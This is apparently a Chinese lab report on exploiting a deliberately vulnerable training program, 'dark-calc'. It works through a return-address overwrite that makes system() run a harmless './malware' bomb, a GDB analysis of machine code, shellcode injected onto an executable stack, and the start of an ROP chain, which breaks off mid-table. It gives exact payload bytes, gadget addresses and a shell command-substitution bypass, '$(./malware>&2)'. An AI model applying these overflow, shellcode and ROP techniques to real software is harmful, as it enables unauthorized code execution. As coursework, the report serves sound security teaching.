图中停在 `0x401a57 <eval+0x80> mov esi, 0x6030d0`：`$rbp = 0x4242424242424242`、`$rsp = 0x721000800ff0`（`% 16 == 0`），正是 `call printf` / `call system` 之前应有的对齐状态；`code` 面板中紧跟着的正是 `0x401a6b mov edi, 0x6030d0` 与 `0x401a70 call 0x4017e0 <system@plt>`。

对照上图：`ret` 弹出的 8 字节正是我们写入的 `0x401a57`；而在 `ret` 执行之前的一刻（`0x4019d6`），`$rsp` 已升到 `0x721000800fe8`，`$rbp` 也已被 `leave` 弹出成我们写入的 `0x4242424242424242`——`leave` 负责“弹出 Saved RBP”、`ret` 负责“弹出返回地址”，二者恰好各取走我们精心放置的一个槽位。此后 `esi`、`edi` 依次被装载，`call printf` 打印出 `Executing:`，紧接着执行 `mov edi, 0x6030d0; call system`。

---

### 3.6 实际运行结果

按 CI 的方式（`cd attack && ./dark-calc < payload`）运行。为了让缓冲行为接近交互式终端，这里加 `stdbuf -o0` 关闭标准输出的块缓冲：

```bash
python3 ../payload.py | stdbuf -o0 ./dark-calc
```

![payload 成功引爆：由 dark-calc 进程触发 bomb](images/task3-bomb.png)

```text
Enter an expression (length up to 15):
Executing: ./malware #AAAAABBBBBBBBW^Z@
...
### The bomb was triggered by the dark-calc process. ###
### You have successfully detonated the bomb! Congratulations! ###
```

`pstree` 片段同时给出了父子关系的直接证据：`dark-calc → sh -c -- ./malware #... → malware`，因此 malware 的祖先链中出现 `dark-calc`，判定通过。

**关于退出状态**：进程最终以 `exit status 135`（128 + 7，SIGBUS）结束。原因是我们覆盖了 `Saved RBP`（`0x4242...`），而 `system()` 返回后 `eval()` 会继续执行 `fflush` 与其 `leave`（`mov rsp, rbp; pop rbp`），对非规范地址的解引用立即触发异常。**炸弹在崩溃之前已经引爆**（`fflush` 保证了输出不丢），验收脚本只检查标准输出中的字符串，因此不影响通过。事实上这恰好说明一次利用只要求“在宿主崩溃前完成目标”，并不要求宿主继续存活。

![eval 结尾的 leave 触发 SIGBUS：system() 与 fflush() 都已返回](images/task3-gdb-inner.png)

上图即 GDB 捕获的崩溃现场：`system()` 与 `fflush()` 早已返回，`$rip = 0x401a85 <eval+0xae> leave`、`reason: SIGBUS`，而 `$rbp` 仍是 `0x4242424242424242`——这正是 `exit status 135` 的来源。

> 顺带一个 I/O 细节：如果不加 `stdbuf -o0`，管道下 `dark-calc` 的 stdout 是全缓冲的，`Enter an expression` 与 `Executing:` 会一直压在缓冲区里，直到 `system()` 返回后的 `fflush(stdout)` 才被刷出，于是终端上会先看到 malware 的炸弹信息、后看到程序自己的提示。这从侧面印证了 `eval()` 在 `system()` 之后紧接着调用 `fflush` 的必要性。

> 进阶实验：若把 `Saved RBP` 填成 `0x721000800ff0`（即 `main` 的帧基址），`eval()` 结尾的 `leave; ret` 就会正常回到 `__wrap_main+17`（`0x401c1f: mov rsp, r12`），dark-calc 可以**优雅地以 `exit status 0` 退出**，实测输出不变。代价是 `0x0000721000800ff0` 的小端序字节序列为 `f0 0f 80 00 10 72 00 00`，`strcpy` 会恰好在 **`0xf0 0x0f 0x80` 之后那个 `0x00`** 处截断，使 `Executing:` 行带上三个不可打印/非 ASCII 字节。

---

### 3.7 讨论

1. **攻击链的完整时间线**：
   `gets()` 越界写 32 字节 → `input()` 的 `Saved RBP`/`Return Address` 被改写 → `leave` 载入伪 `rbp` → `ret` 把 `$rip` 交给 `0x401a57` → `eval` 尾部的 `printf` 打印注入命令 → `system("./malware #...")` → `/bin/sh -c` 启动 `./malware`（父进程即 dark-calc）→ 炸弹引爆 → 宿主在 `eval` 的 `leave` 处 SIGBUS。
2. **为什么这个利用门槛低**：`input()` 的缓冲区只有 16 字节且无边界检查，返回地址仅隔 24 字节；`command_buf` 是位于 `.bss` 段、地址固定的全局数组（非 PIE），一次溢出即可同时完成“控制流劫持”与“命令内容投递”。
3. **不利用溢出的旁路**：直接输入表达式 `$(./malware>&2)`（15 字节，正好不超 `MAXLEN`）也能让 `eval` 拼出的 `echo $(($(./malware>&2)))` 在**算术展开的命令替换**中执行 malware。它确实能打印 Congratulations（输出走 stderr），但这属于“利用程序本来就会执行 shell 命令”的设计缺陷，而非栈溢出利用，且不符合本任务“篡改返回地址”的要求；何况输出被重定向到了 stderr，而评测脚本只匹配 stdout，这条路同样过不了自动化检查。把它记录下来，是为了说明**同一个程序往往同时存在多条相互独立的攻击面**。
4. **防御视角**：本任务成立只依赖两个前提——栈可写（`gets`/`strcpy` 允许越界写）与代码段地址固定（非 PIE，`0x401a57` 才不会变）。值得注意的是，**payload 里没有任何栈地址**，所以即便栈被 ASLR 随机化，这条攻击链依然成立；被随机化的是“栈上机器码的地址”，而那要到任务五（栈空间执行）才会用到。后续任务将依次引入 NX（栈不可执行）、Canary（栈保护）与 ASLR（地址空间随机化）等防护机制，逐步封堵上述前提。

---

## 任务四：用 GDB 检查 `main` 函数的机器码（5 pts 报告）

### 4.1 实验目的：从“字节流”视角理解冯·诺依曼结构

在冯·诺依曼体系结构中，**代码与数据在内存中本质上都是连续排列的字节**，二者的区别仅在于内存页的访问权限以及 CPU 是否将指令指针 `%rip` 指向该区域。本任务通过 GDB 分别以“原始机器码反汇编”、“十六进制字节数据”与“指令序列”三种视角检查 `attack/dark-calc` 中 `main` 函数的 26 字节机器码，深入验证 x86-64 的变长编码、小端序存储与 PC 相对寻址机制，并结合 `vmmap` 核查进程各内存段的权限属性。

---

### 4.2 GDB 多视角检查 `main` 函数机器码

在 GDB 中依次执行 `disassemble /r main`（显示原始字节与汇编对照）、`x/26xb main`（按 26 个无符号字节以数据视角查看）与 `x/7i main`（强制按 7 条指令解析同一段内存），实测输出如下：

![GDB 检查 main 函数的原始机器码与字节流](images/task-4-disassemble-raw.png)

可以看到，`x/26xb main` 打印出的 26 个连续十六进制字节：

```text
55 48 89 e5 b8 00 00 00 00 e8 a6 fe ff ff b8 00 00 00 00 e8 fc fe ff ff eb ea
```

与 `disassemble /r main` 逐条译码出的 7 条指令严格一一对应。

---

### 4.3 逐指令机器码拆解与编码规律验证

下表将 `main` 函数的 7 条指令（`0x401ac3`–`0x401adc`，共 26 字节）逐字节拆解并标注其硬件编码含义：

| 地址 | 偏移 | 长度 | 原始机器码（十六进制） | 汇编指令（Intel） | 字段拆解与编码解析 |
| :---: | :---: | :---: | :--- | :--- | :--- |
| `0x401ac3` | `+0` | 1 B | `55` | `push rbp` | 单字节操作码 `0x50 + 5`（`rbp` 寄存器编号为 5） |
| `0x401ac4` | `+1` | 3 B | `48 89 e5` | `mov rbp, rsp` | `48` = `REX.W` 前缀（64 位操作数）；`89` = `MOV r/m64, r64`；`e5` = ModR/M（`11 100 101`：`mod=11` 寄存器直寻址，`reg=rsp`，`rm=rbp`） |
| `0x401ac7` | `+4` | 5 B | `b8 00 00 00 00` | `mov eax, 0x0` | `b8` = `MOV eax, imm32`；后 4 字节为小端序 32 位立即数 `0x00000000` |
| `0x401acc` | `+9` | 5 B | `e8 a6 fe ff ff` | `call 0x401977 <input>` | `e8` = 近相对调用 `call rel32`；偏移量小端序 `a6 fe ff ff` = `0xfffffea6` = **`-0x15a`** |
| `0x401ad1` | `+14` | 5 B | `b8 00 00 00 00` | `mov eax, 0x0` | 同 `+4`，清零 `eax` |
| `0x401ad6` | `+19` | 5 B | `e8 fc fe ff ff` | `call 0x4019d7 <eval>` | `e8` = 近相对调用 `call rel32`；偏移量小端序 `fc fe ff ff` = `0xfffffefc` = **`-0x104`** |
| `0x401adb` | `+24` | 2 B | `eb ea` | `jmp 0x401ac7 <main+4>` | `eb` = 短相对跳转 `jmp rel8`；偏移量 `0xea`（8 位补码）= **`-0x16`**（`-22`） |

结合上表，可以提炼出 **四个核心计算机系统知识点**：

1. **CISC 变长指令编码**：
   - `main` 的 7 条指令长度分别为 **1、3、5、5、5、5、2 字节**（合计 26 字节），高频简单操作（如 `push rbp`、短跳转 `jmp`）仅占 1~2 字节以压缩代码体积，带 32 位立即数或 32 位偏移的指令则占 5 字节，这是 x86-64 作为复杂指令集（CISC）的典型特征。
2. **ABI 细节与未优化（`-O0`）代码特征**：
   - 源码中 `void input()` 与 `void eval()` 采用无 `void` 形参列表的声明形式，在 C 语言中表示“参数列表未指明”；遵循 x86-64 System V ABI，编译器在每次 `call` 前都会插入 `mov eax, 0x0` 声明传入的浮点向量寄存器个数为 0。
   - 由于程序以 `-O0` 未优化级别编译，清零 `eax` 生成了 5 字节的 `b8 00 00 00 00`（`mov eax, 0x0`），而非高优化级别下更短的 2 字节 `31 c0`（`xor eax, eax`）。
3. **PC 相对寻址（RIP-relative）与二进制补码验算**：
   - 三条控制流转移指令（`e8`、`e8`、`eb`）的机器码中**均未硬编码目标绝对地址**，而是存储了相对于**下一条指令地址（当前 PC）**的有符号补码偏移量：
     $$\text{目标地址} = \text{下一条指令地址} + \text{offset}$$
   - 逐一验算结果如下，全部精确吻合：
     - **`call <input>`（`0x401acc`）**：下一条指令为 `0x401ad1`，32 位有符号补码 `0xfffffea6` $= -346 = -\text{0x15a}$，计算得 `0x401ad1 - 0x15a = 0x401977`（`<input>`）。
     - **`call <eval>`（`0x401ad6`）**：下一条指令为 `0x401adb`，32 位有符号补码 `0xfffffefc` $= -260 = -\text{0x104}$，计算得 `0x401adb - 0x104 = 0x4019d7`（`<eval>`）。
     - **`jmp <main+4>`（`0x401adb`）**：下一条指令为 `0x401add`（`<init_fixed_stack>`），8 位有符号补码 `0xea` $= -22 = -\text{0x16}$，计算得 `0x401add - 0x16 = 0x401ac7`（`<main+4>`）。
   - 这种设计使得函数内部循环与模块内调用与具体加载基址解耦，也是后续理解地址无关代码（PIC/PIE）的基础。
4. **内存段权限对照（`vmmap`）与后续实验铺垫**：
   在 GDB 中停在 `main` 处执行 `vmmap`，查看进程完整的虚拟内存映射与权限标志：

   ![dark-calc 的虚拟内存映射与段权限 vmmap](images/task-4-vmmap.png)

   对照各关键内存区域的权限（`Perm`）：

   | 虚拟地址范围 | 权限 | 所属区域 | 含义与安全意义 |
   | :--- | :---: | :--- | :--- |
   | `0x400000`–`0x402000` | **`r-x`** | `dark-calc` 代码段（`.text`） | `main`（`0x401ac3`）所在区域：可读、可执行、**不可写**（防止运行时直接改写代码） |
   | `0x603000`–`0x604000` | **`rw-`** | `dark-calc` 数据段（`.data`/`.bss`） | `command_buf`（`0x6030d0`）所在区域：可读、可写、**不可执行** |
   | `0x721000001000`–`0x721000801000` | **`rwx`** | 固定栈区（8 MiB，上下各有 `---` 保护页） | 由 `__wrap_main` / `init_fixed_stack` 映射并赋予 **`rwx`** 权限：**既可写又可执行** |
   | `0x7ffffffdd000`–`0x7ffffffff000` | **`rw-`** | 系统默认 `[stack]` | Linux 现代默认栈仅可读写、不可执行（NX 开启） |

   这一观察完美呼应了任务一中在寄存器面板看到的 `<mprotect>` 与 `<init_fixed_stack>`：操作系统原本为默认 `[stack]` 开启了不可执行保护（`rw-`），而 `dark-calc` 专门切换到了一个地址固定且带有 **`rwx` 权限**的自定义栈区域——**正是因为这片栈内存同时具备“可写（`w`）”与“可执行（`x`）”属性，写入栈中的字节流才有可能在 `%rip` 指向它时被 CPU 当作机器码执行**，这直接为任务五（栈空间执行）与任务六（NX 防护与 ROP）埋下了伏笔。

---

## 任务五：栈空间执行（25 pts 测试 + 5 pts 报告）

### 5.1 目标拆解：为什么这次必须“自己写指令”

本任务要求程序的输出中包含 `Hope A will be your grade!`。这个字符串只能由 `grade_eval` 产生，而且只有参数恰好为 4 时才打印（`4 - grade + 'A' = 'A'`）：

```c
void grade_eval(int grade) {
  if (grade == 4) printf("\n\033[31m Hope %c will be your grade! \n", 4 - grade + 'A');
  fflush(stdout);
  return;
}
```

与任务三相比，这次多了一个硬约束：**必须“带参数”调用一个函数**。任务三只需要改写 8 字节返回地址就能复用 `eval()` 里现成的 `system()` 调用；而 `grade_eval` 在程序中**没有任何调用点**——在反汇编中搜索 `0x401a87`，只命中它自己的函数头：

```text
0000000000401a87 <grade_eval>:
  401a87: 55                    push   rbp
```

没有任何一条现成指令会“把 4 放进 `edi` 再调用 `grade_eval`”。所以这次要做的不是“复用代码”，而是**自己造一条指令序列放进栈里，再让 `%rip` 指向它**——这正是任务五与任务三的本质区别。

---

### 5.2 两个前提：栈可执行、地址固定

任务四 4.3 第 4 点（`vmmap`）已经给出了第一个前提：`dark-calc` 使用的固定栈区 `0x721000001000`–`0x721000801000` 权限是 **`rwx`**。这里补充它的成因：

```text
init_fixed_stack:
  mmap(0x721000000000, 0x802000, PROT_READ|PROT_WRITE|PROT_EXEC(7),
       MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0)
  mprotect(base,           0x1000, PROT_NONE)   ; 低端哨兵页
  mprotect(base + 0x801000, 0x1000, PROT_NONE)  ; 高端哨兵页
  fixed_stack_top = base + 0x801000
```

两点值得强调：

1. **`GNU_STACK` 本身是 `RW` 而不是 `RWX`**。也就是说，系统默认栈仍然受 NX 保护；这块可执行栈是 `init_fixed_stack` 用 `mmap(PROT_EXEC)` **专门造出来**的。实验里“栈可执行”不是天然属性，而是被刻意安排的“楚门的世界”。
2. **地址固定来自 `MAP_FIXED`**。`fixed_stack_top = 0x721000801000`，`main` 的帧紧贴其下，于是 `input()` 的 `expression` 永远位于 **`0x721000800fd0`**。这正是实验环境刻意屏蔽栈地址随机化（ASLR）的具体机制：连续两次运行，栈上缓冲区地址完全一致，因此可以把它写死进 payload。

---

### 5.3 空间账本：24 字节主空间 + 高地址可借用 16 字节（实借 8 字节）

| 区间 | 归属 | 可否放代码 |
| :--- | :--- | :--- |
| `0x721000800fd0`–`0x721000800fdf`（16 B） | `expression[16]` | ✔ |
| `0x721000800fe0`–`0x721000800fe7`（8 B） | `Saved RBP` | ✔（本任务不需要真实 `rbp`） |
| `0x721000800fe8`–`0x721000800fef`（8 B） | `Return Address` | ✘ 必须放跳转目标 |
| `0x721000800ff0`–`0x721000800fff`（16 B） | `main` 的 `Saved RBP` / 返回地址 | ✔ 可借用（`gets` 不检查长度），但**不能写到 `0x721000801000`**（哨兵页） |

也就是说：机器码主体最多 24 字节，另外高地址还“遗留”了 16 字节可用空间（本方案实际只借用前 8 字节 `0x...ff0`–`0x...ff7` 作为收尾跳板）——同时 `gets()` 的终止符 `'\0'` 也必须落在哨兵页之前，所以 payload 总长不能超过 47 字节。

---

### 5.4 11 字节的机器码：设计与三条决策

```text
0x721000800fd0:  6a 04              push 4
0x721000800fd2:  5f                 pop rdi             ; edi = 4
0x721000800fd3:  b8 87 1a 40 00     mov eax, 0x401a87   ; grade_eval
0x721000800fd8:  ff d0              call rax
0x721000800fda:  c3                 ret                 ; 返回 [0x...ff0] 处布置的 0x401c1f
```

**决策 ①：为什么不能用 `call 0x401a87`（`e8 rel32`）？**
`rel32` 是一个 32 位补码偏移（`e8`/`e9` 后跟 4 字节），只能覆盖 $\pm 2^{31}$ 字节。而这段代码在栈上 `0x721000800fd0`、目标在代码段 `0x00401a87`，两者相距：

```text
0x721000800fd0 - 0x00401a87 = 0x7210003ff549 ≈ 1.25 × 10^14
```

约为 $2^{31}$（$\approx 2.1 \times 10^9$）的 **5 万多倍**，`e8`/`e9` 根本编不出来。所以只能走“把绝对地址放进寄存器再间接 `call`”这条路。

**决策 ②：为什么是 `call rax` 而不是 `push 0x401a87; ret`？**
`push + ret` 组合也能跳过去，但它把“返回地址”完全交给了栈：`grade_eval` 结尾的 `ret` 会从 `0x...fe8` 弹出我们写进 `Return Address` 槽的**栈上代码入口**，于是控制流重入同一段机器码。更糟的是，`grade_eval` 自己会执行 `mov DWORD PTR [rbp-0x4], edi`，把 `4` 写到 `0x721000800fdc`——而 `push/ret` 版的 `ret` 指令恰好就落在那里，重入时执行的已经是被改写成 `04 00 00 00` 的垃圾字节（见 5.8 的对照实验，程序在 `0x721000800fde` 崩溃）。

`call rax` 则把“下一条指令”`0x721000800fda` 压栈，`grade_eval` 返回时精确回到我们自己的 `ret`，控制权重新回到手里。**“返回地址可控”是这里真正的设计要点**，而不是“能不能跳过去”。

**决策 ③：为什么 `ret` 要回到 `__wrap_main+17`？**
`ret` 从 `0x...ff0` 弹出我们额外写入的 `0x401c1f`，即 `__wrap_main` 中 `call main` 之后的 `mov rsp, r12`。`__wrap_main` 在启动时把**原始系统栈顶**存进了 `r12`，而 `r12` 是 callee-saved，`grade_eval`、`printf` 都不会破坏它；于是 `mov rsp, r12; pop r12; ret` 把栈换回系统栈并退回 libc，进程**正常退出**，而不是打印完就崩溃。

---

### 5.5 栈对齐核对（任务三那条规则的第二次应用）

| 时刻 | `$rsp` | `% 16` | 是否符合 ABI |
| :--- | :---: | :---: | :--- |
| `input` 的 `ret` 弹出后（机器码入口） | `0x721000800ff0` | 0 | — |
| `push 4; pop rdi` 之后（`call rax` 前） | `0x721000800ff0` | **0** | ✔ `call` 前要求 0 |
| `grade_eval` 入口 | `0x721000800fe8` | **8** | ✔ 函数入口要求 8 |
| `grade_eval` 内 `sub rsp,0x10` 后（`call printf` 前） | `0x721000800fd0` | 0 | ✔ |

`push 4` / `pop rdi` 一进一出，`%rsp` 净值不变，因此这里**天然对齐，不需要任何额外修正**；这与任务三“直跳 `system@plt` 需要垫一条 `ret`”恰好是同一条 ABI 规则的两个推论。

---

### 5.6 payload 的字节级构造

`payload_dark.py` 共输出 **40 字节**：

```text
00000000: 6a04 5fb8 871a 4000 ffd0 c390 9090 9090  j._...@.........
00000010: 9090 9090 9090 9090 d00f 8000 1072 0000  .............r..
00000020: 1f1c 4000 0000 0000                      ..@.....
```

| 偏移 | 字节 | 覆盖对象 | 含义 |
| :---: | :--- | :--- | :--- |
| `0x00`–`0x0a` | `6a 04 5f b8 87 1a 40 00 ff d0 c3` | `expression[0..10]` | 11 字节机器码 |
| `0x0b`–`0x0f` | `90` × 5 | `expression[11..15]` | NOP 填充（不含 `0x0a`） |
| `0x10`–`0x17` | `90` × 8 | `Saved RBP` | 会被 `grade_eval` 的 `push rbp` 覆盖 |
| `0x18`–`0x1f` | `d0 0f 80 00 10 72 00 00` | `Return Address` | `0x721000800fd0`：机器码入口 |
| `0x20`–`0x27` | `1f 1c 40 00 00 00 00 00` | `main` 的 `Saved RBP` | `0x401c1f`：`ret` 的收尾目标 |

此外，机器码首字节为 `0x6a != 0x00`，因此顺利通过了 `input()` 开头 `strlen(expression) == 0` 的空串检查，不会提前触发 `exit(0)`；而随后的 `strcpy(command_buf, expression)` 会在偏移 `0x07`（第 8 个字节）处的 `0x00` 截断，只拷入 `6a 04 5f b8 87 1a 40` 这 7 个字节——这对本任务无影响（`command_buf` 不会被用到）。

---

### 5.7 GDB 现场验证

#### （1）`input()` 的 `leave` 之前：栈上的“三段式”全部就位

![GDB 停在 leave：栈上机器码 / 返回地址 / 收尾槽](images/task-5-stack-shots.png)

```text
0x721000800fd0: 0x00401a87b85f046a  0x9090909090c3d0ff
0x721000800fe0: 0x9090909090909090  0x0000721000800fd0
0x721000800ff0: 0x0000000000401c1f  0x0000000000401c00
```

- `0x...fd0`、`0x...fd8` 两个 qword 拼起来正是 `6a 04 5f b8 87 1a 40 00 ff d0 c3`；
- `0x...fe8` 已被改成 `0x721000800fd0`（栈上代码入口），`0x...ff0` 是 `0x401c1f`（收尾槽）；
- 顺带一个细节：`0x...ff8` 从 `0x401c1f` 变成了 `0x401c00`——这是 `gets()` 在 payload 末尾补写的 `'\0'` 落在了 `main` 的返回地址最低字节上。因为这条返回路径已经不会被用到，所以无影响。
- 呼应任务三 3.5(1) 的观察：此时 GEF 的 `trace` 面板已经顺着栈上的返回地址自动还原出了整条被重构的调用链：`input() → 0x721000800fd0 (push 0x4) → __wrap_main() → __libc_start_call_main()`。

#### （2）`ret` 之后：`%rip` 真的落在栈上

![执行 input 的 ret 后，rip 落在栈上并反汇编出我们写的指令](images/task-5-run-on-stack.png)

```text
rip=0x721000800fd0  rsp=0x721000800ff0  rsp%16=0
=> 0x721000800fd0: push   0x4
   0x721000800fd2: pop    rdi
   0x721000800fd3: mov    eax,0x401a87
   0x721000800fd8: call   rax
   0x721000800fda: ret
```

`x/11i $rip` 把栈上的数据当成指令成功反汇编，且与设计完全一致——这是“代码与数据没有本质区别，区别只在 `%rip` 是否指向它”的直接证据。

#### （3）`grade_eval` 入口：参数、对齐与完整返回链核验

![GDB 停在 grade_eval 入口：rdi=4、栈对齐、完整调用链与正常退出](images/task-5-rdi4-print-exit.png)

单步执行 `call rax` 进入 `grade_eval` 时，上图一次给出了全部关键证据：
- 寄存器与栈对齐：`$rip = 0x401a87 <grade_eval+0>`、`$rdi = 0x4`（即 `$edi = 4`）、`$rsp = 0x721000800fe8`（`% 16 == 8`，严格符合 ABI 函数入口对齐要求）；
- 栈顶与返回链：`[$rsp]` 处正是 `call rax` 压入的 `0x721000800fda`（`ret`），紧邻其上 `+0x0008` 处为收尾槽 `0x401c1f <__wrap_main+0011>`，`trace` 面板完整显示 `grade_eval() → 0x721000800fda (ret) → __wrap_main() → __libc_start_call_main()`；
- 继续执行 `c` 后，程序打印红色 `Hope A will be your grade!` 并提示 `[Inferior 1 ... exited normally]`。

#### （4）实测输出与退出状态

```text
$ python3 ../payload_dark.py | stdbuf -o0 ./dark-calc; echo "exit=$?"
Enter an expression (length up to 15):

 Hope A will be your grade! 
exit=0
```

![payload 成功执行栈上机器码并正常退出](images/task-5-hope-a.png)

与任务三打印完就 SIGBUS 不同，这次进程以 **`exit status 0` 正常退出**：机器码末尾的 `ret` 经 `__wrap_main+17` 把栈换回系统栈，`__libc_start_call_main` 正常返回。

---

### 5.8 对照实验：为什么这两个细节重要

| 变体 | 改动 | 实测结果 | 结论 |
| :--- | :--- | :--- | :--- |
| **本方案** | 11 B 机器码 + `call rax` + 收尾槽 | 打印一次，`exit status 0` | — |
| 对照 A | 去掉 `0x...ff0` 的收尾槽（32 B） | 打印一次后 **SIGSEGV @ `0x7fffffffe000`** | 机器码末尾的 `ret` 会弹到 `main` 的旧 `Saved RBP` 上，收尾槽不是可有可无 |
| 对照 B | `call rax` 换成 `sub rsp,8; …; push 0x401a87; ret`（补到对齐） | 打印一次后 **SIGSEGV @ `0x721000800fde`** | 控制流重入栈上代码，而 `ret` 字节已被 `grade_eval` 的 `mov [rbp-0x4], edi` 覆盖成 `04 00 00 00` |

对照 B 特别能说明问题：`grade_eval` 的栈帧正好压在我们机器码的尾部（`mov DWORD PTR [rbp-0x4], edi` 会向 `0x721000800fdc`–`0x721000800fdf` 写入 `04 00 00 00`），**“能跳上去执行一次”与“执行完还能安全返回”是两件事**。这也反过来揭示了主方案的一条隐含成功前提：**将机器码紧凑地控制在 11 字节（止步于 `0x721000800fda`），刚好把 `0x...fdc`–`0x...fdf` 留给了无害的 NOP 填充区**——如果机器码超过 12 字节，即便采用 `call rax`，`grade_eval` 写入局部参数时也会踩坏位于尾部的 `ret` 指令。

---

### 5.9 小结

- 任务五首次实现了**真正的代码注入**：注入的不是数据、不是地址，而是会被 CPU 当作指令执行的字节流。
- 它同时依赖两个脆弱前提：**栈可执行**（`init_fixed_stack` 的 `PROT_EXEC`）与**地址可预测**（`MAP_FIXED`）。后续的 NX 与 ASLR 正是分别封堵这两点：前者让 `rwx` 变成 `rw`，后者让地址每次运行都不同。
- 因此任务六不能再用“跳到自己写的代码”这条路，只能退而求其次：**用程序自身 `.text` 段里现成的指令片段（gadget）拼出想要的程序**——这就是 ROP。

---

## 任务六：ROP（10 pts 测试 + 10 pts 报告）

### 6.1 攻击面：`dark-calc-nx` 的保护配置

先用 GEF 的 `checksec` 与 `vmmap` 摸清靶子的防护：

![dark-calc-nx 的 checksec 与 vmmap](images/task6-check.png)

```text
Canary   : ✘        NX    : ✔        PIE   : ✘
Fortify  : ✘        RELRO : Partial
```

`vmmap` 中两条关键映射：

| 地址范围 | 权限 | 含义 |
| :--- | :---: | :--- |
| `0x400000`–`0x402000` | **`r-x`** | 代码段：可执行、不可写，装载基址固定 |
| `0x7ffffffdd000`–`0x7ffffffff000` | **`rw-`** | `[stack]`：可读写、**不可执行** |

与任务四里 `dark-calc` 的固定栈（`rwx`）对照，可以得出三个直接结论：

1. **NX 生效**：栈页只有 `rw-`，任务五“把机器码写进栈再跳上去”的做法必然在取指时触发保护异常（`SIGSEGV`）。
2. **非 PIE**：可执行文件类型是 `ET_EXEC`，装载基址恒为 `0x400000`，所以 `.text` 段里每条指令（乃至每条指令**中间**的字节）的地址都是常量，可以写死进 payload。
3. **无 Canary、但栈地址随机**：`dark-calc-nx` 既没有 `__stack_chk_fail`，也没有 `dark-calc` 里的 `__wrap_main` / `init_fixed_stack`（全二进制搜不到 `0x721000…` 常量），因此 `input()` 用的是真实进程栈，地址随 ASLR 变化——这一点后面会决定 payload 能写什么、不能写什么。

---

### 6.2 ROP 的核心：把代码段当成“指令碎片库”

NX 只禁止“执行数据页”，却无法禁止“把 `%rip` 指向代码段里任意一个字节”。于是攻击者换个思路：**不再注入新指令，而是复用程序自己的指令碎片（gadget），用 `ret` 把它们串起来。**

一条 `ret` 的语义是

$$\text{ret}:\quad rip \leftarrow [rsp],\qquad rsp \leftarrow rsp + 8$$

所以 **栈上每连续 8 字节就是一个“程序步”**：`ret` 把它弹进 `%rip`，控制流就转移到该地址；若那里恰好是一条以 `ret` 结尾的短指令序列，执行完又会弹下一个 8 字节。把“地址 → 数据 → 地址 → …”排成一条链，就等于用程序自己的指令拼出了一段新程序。这就是 ROP（Return-Oriented Programming）。

本任务要拼出的“程序”极其简单：

```text
pop rdi ; ret      →  rdi = 4
grade_eval         →  printf(" Hope A will be your grade! ")
```

---

### 6.3 Gadget 侦察：从 `__libc_csu_init` 里“错位”读出 `pop rdi`

先确认目标函数的入口与行为（`disassemble input` / `disassemble grade_eval`）：

![disassemble input 与 disassemble grade_eval](images/task6-disassemble.png)

- `input()` 位于 `0x401868`，`expression` 仍是 `[rbp-0x10]` 处的 16 字节数组，`leave`/`ret` 在 `0x4018c6`/`0x4018c7`——溢出点与任务一完全相同，只是**基址不同**（`dark-calc` 的 `input` 在 `0x401977`）。
- `grade_eval()` 位于 `0x401978`，其参数检查是 `cmp DWORD PTR [rbp-0x4], 0x4`（`0x401983`），只有参数为 4 才会走到 `printf`。

实验提示指出 gadget 位于 `0x4019d0`–`0x401ae3`，这正是编译器生成的 `__libc_csu_init`。它的尾部是经典的“寄存器弹栈”序列：

![在 __libc_csu_init 中错位解码出 pop rdi; ret](images/task6-gadget-shift.png)

GEF 按正常指令边界反汇编时，`0x401a30` 处是 `pop r14`、`0x401a32` 处是 `pop r15`，看不到 `pop rdi`；但只要**把起始地址右移一个字节**，从 `0x401a33` 开始读：

```text
0x401a32:  41 5f     pop r15      ; 41 = REX.B（把 5f 扩展成 pop r15）
0x401a33:     5f     pop rdi      ; 错位后：5f 单独成一条指令（pop rdi）
0x401a34:     c3     ret
```

于是 `0x401a33` 就是一个可用的 **`pop rdi ; ret`**。这利用了 x86-64 的**变长指令编码**：任何字节都可以是某条指令的开头，线性反汇编器不会主动枚举这些“指令中间”的入口，所以 gadget 必须靠字节扫描或手工寻找。

本任务用到的全部地址：

| 地址 | 字节 | 指令 | 来源 |
| :---: | :---: | :--- | :--- |
| `0x401a33` | `5f c3` | `pop rdi ; ret` | `pop r15` 的第二个字节 + 随后的 `ret` |
| `0x401a34` | `c3` | `ret` | `__libc_csu_init` 的尾声 |
| `0x401978` | — | `grade_eval` 入口 | 目标函数 |
| `0x4019b4` | — | `main` 入口 | 收尾用（见 6.5） |

---

### 6.4 栈对齐：一条 `ret` 值 8 字节，也值一个“模 16”

ROP 链最常见的翻车点是栈对齐。设 `input()` 的帧基址为 `%rbp`，由任务一已知 `expression` 位于 `%rbp-0x10`、返回地址位于 `%rbp+8`，且

$$\text{rbp} \equiv 0 \pmod{16}$$

因为 `input` 在 `sub rsp, 0x10` 之后 `%rsp` 是 16 的整数倍，此后 `%rsp` 与 `%rbp` 同余。`leave; ret` 弹出返回地址后：

$$\text{rsp} = \text{rbp} + 16 \equiv 0 \pmod{16}$$

此后链每消费一个 qword，`%rsp` 就加 8。若链的第 $n$ 个 qword 刚被弹出，则

$$\text{rsp}_n = \text{rbp} + 8(n+1),\qquad \text{rsp}_n \bmod 16 = 8(n+1) \bmod 16$$

而 System V ABI 要求**函数入口**处 $\text{rsp} \equiv 8 \pmod{16}$。代入候选链：

| 已弹出 qword 数 $n$ | 位置 | $\text{rsp}_n$ | $\text{rsp}_n \bmod 16$ | 作为 `grade_eval` 入口是否合格 |
| :---: | :--- | :---: | :---: | :---: |
| 1 | `pop rdi` | $\text{rbp}+16$ | 0 | — |
| 2 | `4` | $\text{rbp}+24$ | 8 | — |
| 3 | 直接放 `grade_eval` | $\text{rbp}+32$ | **0** | ✘ 差 8 |
| 4 | 先过一条 `ret` 再进 `grade_eval` | $\text{rbp}+40$ | **8** | ✔ |

所以链里必须**在 `grade_eval` 之前垫一条裸 `ret`**（`0x401a34`）：它只做 $\text{rsp} \leftarrow \text{rsp}+8$，正好把对齐“推”回 ABI 要求的位置。这与任务三“直跳 `system@plt` 需要垫 `ret`”、任务五“`call rax` 天然满足对齐”是**同一条规则的三次应用**。

---

### 6.5 链的设计与 payload 布局

综合 6.3 与 6.4，`payload_rop.py` 生成 72 字节：

$$\text{payload} = \underbrace{16}_{expression} + \underbrace{8}_{Saved\ RBP} + \underbrace{6 \times 8}_{ROP\ 链} = 72\ \text{B}$$

| 偏移 | 内容 | 作用 |
| :---: | :--- | :--- |
| `0x00`–`0x0f` | `A` × 16 | 填满 `expression[16]` |
| `0x10`–`0x17` | `B` × 8 | 覆盖 `Saved RBP` |
| `0x18` | `0x401a33` | `pop rdi ; ret` |
| `0x20` | `4` | `rdi = 4` |
| `0x28` | `0x401a34` | 裸 `ret`：对齐（6.4） |
